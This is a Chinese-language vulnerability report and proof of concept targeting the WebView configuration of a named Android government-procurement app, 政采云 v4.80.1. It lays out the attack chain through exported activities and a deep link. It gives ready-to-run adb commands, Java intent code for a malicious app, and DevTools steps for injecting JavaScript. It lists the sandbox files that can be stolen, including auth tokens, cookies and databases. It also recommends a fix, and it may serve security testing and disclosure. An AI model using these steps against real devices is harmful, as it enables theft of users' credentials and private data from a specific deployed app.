# WebView File Access PoC — 漏洞分析报告

## 漏洞选择理由

从17个高危漏洞中，选择 **#10: WebView setAllowUniversalAccessFromFileURLs=true** 作为利用目标，理由如下：

| 评估维度 | #10 WebView file access | #4 Intent.parseUri | #11 SSL ignore | #9 SQL injection |
|---------|------------------------|-------------------|----------------|-----------------|
| **利用难度** | ⭐ 极低 | ⭐⭐ 低 | ⭐⭐⭐⭐ 高 | ⭐⭐⭐ 中 |
| **可触达性** | ✅ 通过 exported Activity | ❌ AdActivity unexported | ❌ 需要 MITM | ❌ 内部 DB |
| **效果可见性** | ✅ 直接读取文件内容 | ⚠️ 仅启动 Activity | ⚠️ 需要网络劫持 | ⚠️ 内部数据 |
| **无需前置条件** | ✅ 仅需 ADB | ❌ 需要广告 SDK 触发 | ❌ 需要网络位置 | ❌ 需要控制输入 |
| **影响范围** | 🔴 全部应用沙箱文件 | 🟡 特定组件 | 🟡 网络流量 | 🟡 内部 DB |

## 漏洞详情

### 基本信息

- **目标应用**: 政采云 (`cn.gov.zcy.gpcclient`) v4.80.1
- **漏洞文件**: `cn/gov/zcy/gpcclient/views/ZcyWebView.java:102`
- **漏洞类型**: CWE-939 - 跨域策略不当
- **CVSS 3.1 评分**: 7.5 (High)

### 漏洞代码

```java
// ZcyWebView.java:88-107
public ZcyWebView(Context context, AttributeSet attributeSet) {
    super(context, attributeSet);
    // ...
    WebView.setWebContentsDebuggingEnabled(true);    // ← 可远程调试!
    getSettings().setJavaScriptEnabled(true);          // ← JS 可执行
    getSettings().setAllowFileAccess(true);            // ← 文件访问
    getSettings().setAllowFileAccessFromFileURLs(true);    // ← file:// 跨源!
    getSettings().setAllowUniversalAccessFromFileURLs(true); // ← 任意跨源!
    getSettings().setAllowContentAccess(true);         // ← content:// 访问!
    getSettings().setDomStorageEnabled(true);
    getSettings().setDatabaseEnabled(true);
    // ...
}
```

### 攻击链路

```
┌─────────────────────────────────────────────────────────────────┐
│  攻击者 (ADB / 恶意 App / QR Code / NFC)                       │
└──────────────────────┬──────────────────────────────────────────┘
                       │ Intent ACTION_VIEW
                       ▼
┌─────────────────────────────────────────────────────────────────┐
│  SchemaActivity (exported=true)                                 │
│  deep link: zcy://app/client?url=<ATTACKER_URL>                │
│  → 解析 URL 参数，传递给 ZcyMainActivity                       │
└──────────────────────┬──────────────────────────────────────────┘
                       │ startActivity
                       ▼
┌─────────────────────────────────────────────────────────────────┐
│  ZcyMainActivity (exported=true)                                │
│  → 接收 url 参数，创建 ZcyWebViewFragment                     │
└──────────────────────┬──────────────────────────────────────────┘
                       │ Fragment transaction
                       ▼
┌─────────────────────────────────────────────────────────────────┐
│  ZcyWebViewFragment                                             │
│  → onCreateView() 创建 ZcyWebView                              │
│  → onActivityCreated() → s() → loadUrl(url)                    │
└──────────────────────┬──────────────────────────────────────────┘
                       │ loadUrl
                       ▼
┌─────────────────────────────────────────────────────────────────┐
│  ZcyWebView (VULNERABLE!)                                       │
│  setAllowUniversalAccessFromFileURLs(true)                      │
│  setAllowFileAccessFromFileURLs(true)                           │
│  setWebContentsDebuggingEnabled(true)                           │
│                                                                 │
│  ← file:// URL 加载后，JS 可读任意本地文件                     │
│  ← XHR/fetch 可跨源访问 file:// 和 content://                  │
│  ← Chrome DevTools 可远程调试                                   │
└──────────────────────┬──────────────────────────────────────────┘
                       │ XHR / fetch
                       ▼
┌─────────────────────────────────────────────────────────────────┐
│  /data/data/cn.gov.zcy.gpcclient/                              │
│  ├── shared_prefs/  ← auth tokens, session, user prefs         │
│  ├── databases/     ← user data, messages, cache               │
│  ├── app_webview/   ← cookies, local storage, cache            │
│  └── files/         ← app private files                        │
└─────────────────────────────────────────────────────────────────┘
```

## 利用方式

### 方式 1: ADB 直接启动 (最可靠)

```bash
# 1. 推送 exploit HTML 到设备
adb push exploit.html /sdcard/Download/exploit.html

# 2. 启动 H5Activity 加载 file:// URL
adb shell am start \
    -n cn.gov.zcy.gpcclient/.ui.activity.H5Activity \
    --es url "file:///sdcard/Download/exploit.html" \
    --es title "POC"

# 3. WebView 加载 HTML，JS 读取敏感文件
#    setAllowUniversalAccessFromFileURLs=true 允许 XHR 跨源
```

### 方式 2: SchemaActivity Deep Link

```bash
# 通过 exported 的 SchemaActivity deep link
adb shell am start -a android.intent.action.VIEW \
    -d "zcy://app/client?url=file:///sdcard/Download/exploit.html"
```

### 方式 3: 恶意 App 触发

```java
// 恶意 App 中发送 Intent
Intent intent = new Intent();
intent.setClassName("cn.gov.zcy.gpcclient",
    "cn.gov.zcy.gpcclient.ui.activity.ZcyMainActivity");
intent.putExtra("url", "file:///sdcard/Download/exploit.html");
intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
startActivity(intent);
```

### 方式 4: Chrome DevTools 远程调试

```bash
# ZcyWebView.setWebContentsDebuggingEnabled(true)
# 可通过 Chrome DevTools 远程注入 JS

# 1. 查找 debug socket
adb shell cat /proc/net/unix | grep webview_devtools

# 2. 端口转发
adb forward tcp:9222 localabstract:webview_devtools_remote_*

# 3. 在 Chrome 中打开 chrome://inspect
# 4. 连接 WebView，在 Console 中执行任意 JS
```

## 可窃取的数据

| 文件路径 | 内容 | 敏感度 |
|---------|------|-------|
| `shared_prefs/*_preferences.xml` | 登录态、用户信息、token | 🔴 |
| `shared_prefs/FlutterSharedPreferences.xml` | Flutter 存储的配置 | 🔴 |
| `app_webview/Cookies` | WebView cookies | 🔴 |
| `databases/*.db` | 本地数据库 | 🟡 |
| `files/config.json` | 应用配置 | 🟡 |
| `/proc/self/maps` | 内存映射 (ASLR 绕过) | 🟡 |

## 修复建议

```java
// 修复 ZcyWebView.java
public ZcyWebView(Context context, AttributeSet attributeSet) {
    super(context, attributeSet);
    // ...
    getSettings().setJavaScriptEnabled(true);
    getSettings().setAllowFileAccess(false);                    // ← 禁止文件访问
    getSettings().setAllowFileAccessFromFileURLs(false);        // ← 禁止 file:// 跨源
    getSettings().setAllowUniversalAccessFromFileURLs(false);   // ← 禁止跨源访问
    getSettings().setAllowContentAccess(false);                 // ← 禁止 content://
    WebView.setWebContentsDebuggingEnabled(false);              // ← 生产环境禁用调试
    // ...

    // 加载 URL 前校验 scheme
    setWebViewClient(new WebViewClient() {
        @Override
        public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
            String url = request.getUrl().toString();
            if (url.startsWith("file://") || url.startsWith("content://")) {
                return true; // 阻止 file:// 和 content:// URL
            }
            if (!url.startsWith("https://")) {
                return true; // 仅允许 HTTPS
            }
            return false;
        }
    });
}
```

## PoC 文件清单

| 文件 | 说明 |
|------|------|
| `exploit.html` | 前端漏洞利用载荷，读取本地文件并展示 |
| `ExploitActivity.java` | Android App PoC，演示多种触发方式 |
| `run_exploit.sh` | 交互式自动化利用脚本 |
| `one_click_exploit.sh` | 一键式利用脚本 |
| `VULN_REPORT.md` | 本报告 |
